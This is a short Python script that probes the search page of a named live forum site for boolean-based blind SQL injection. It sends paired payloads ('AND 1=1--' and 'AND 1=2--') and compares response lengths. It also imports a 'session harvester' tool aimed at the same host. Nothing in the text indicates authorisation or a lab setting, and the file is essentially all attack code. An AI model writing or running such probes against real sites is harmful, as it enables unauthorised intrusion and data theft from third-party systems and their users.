import sys; sys.path.insert(0, '.')
from tools.session_harvester import SessionHarvester
import os

h = SessionHarvester('https://forum.1win.com')
h.harvest_homepage()

def get_search_len(payload):
    url = f"{h.target}/search/?q={payload}"
    resp = h._curl_browser(url)
    return len(resp["body"]), resp["status"]

len1, s1 = get_search_len("test' AND 1=1--")
len2, s2 = get_search_len("test' AND 1=2--")

print(f"Payload 1 (1=1): Status {s1}, Length {len1}")
print(f"Payload 2 (1=2): Status {s2}, Length {len2}")
if len1 != len2:
    print("[!] DIFFERENCE DETECTED — Possible Boolean SQLi")
else:
    print("No difference.")
